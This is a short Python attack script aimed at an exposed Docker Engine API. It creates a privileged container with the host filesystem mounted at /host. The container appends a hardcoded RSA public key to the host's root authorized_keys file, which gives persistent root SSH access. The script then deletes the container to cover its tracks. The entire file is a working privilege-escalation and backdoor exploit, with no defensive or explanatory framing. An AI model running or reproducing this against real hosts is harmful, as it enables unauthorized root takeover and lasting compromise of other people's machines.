#!/usr/bin/env python3
"""Create container with host mount to write SSH key - fixed"""
import os
import json, urllib.request, time

BASE = os.environ.get("DOCKER_API_BASE", "http://127.0.0.1:2375")
PUBKEY = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC1MLAcmUq2JVVv2FIuYMdYbSVFjzrxoZ684IBG1k3K8QQ6KsgYdbXVToxBFl+JgTmjPk6RwRFEDK10uADwDm+GAspQZZ9y672hQo6zU1QdIaIcLRGelNboslo64fo0SvIoji1GwEmHTMbrUg5rPICIsDbD+aKgAlcMLJ/qgwXgaCFOho+Wq1fYNCUjc/oOCVB9+KFPMgWaUqTqvV4/zF061YGrl+YplS/i6pBAgzs8R2Q4I4jqWvMz3TWuv3270PwLt7AjLbQ0BcWyAZpIxvhrFJ74fsjF0GOqrH4ltE3GvC4lzPtZ0240RKSJpozRHULlOa6Z0sLycy7eBM7PRm9R administrator@PC-20260722KPNG"

# Step 1: Create container
cfg = {
    "Image": "nginx:alpine",
    "Cmd": ["/bin/sh", "-c", "mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh && echo '" + PUBKEY + "' >> /host/root/.ssh/authorized_keys && chmod 600 /host/root/.ssh/authorized_keys && echo 'DONE: lines=' && wc -l /host/root/.ssh/authorized_keys"],
    "HostConfig": {"Binds": ["/:/host"], "Privileged": True}
}
req = urllib.request.Request(BASE + "/containers/create", data=json.dumps(cfg).encode(), method="POST",
                            headers={"Content-Type": "application/json"})
resp = json.loads(urllib.request.urlopen(req, timeout=15).read())
nid = resp.get("Id", "")
if not nid:
    print(f"Create failed: {resp}")
    exit(1)
print(f"Created: {nid[:12]}")

# Step 2: Start and wait for completion
urllib.request.urlopen(urllib.request.Request(BASE + f"/containers/{nid}/start", data=b"{}", method="POST",
                      headers={"Content-Type": "application/json"}), timeout=15)
time.sleep(5)

# Step 3: Get logs
raw = urllib.request.urlopen(urllib.request.Request(BASE + f"/containers/{nid}/logs?stdout=1&stderr=1"), timeout=15).read()
if isinstance(raw, bytes):
    text = raw.decode("utf-8", "replace")
    for line in text.split("\n"):
        if len(line) > 8:
            print(line[8:])
        else:
            print(line)

# Step 4: Cleanup
urllib.request.urlopen(urllib.request.Request(BASE + f"/containers/{nid}?force=true", method="DELETE"), timeout=15)
print("Cleaned up")
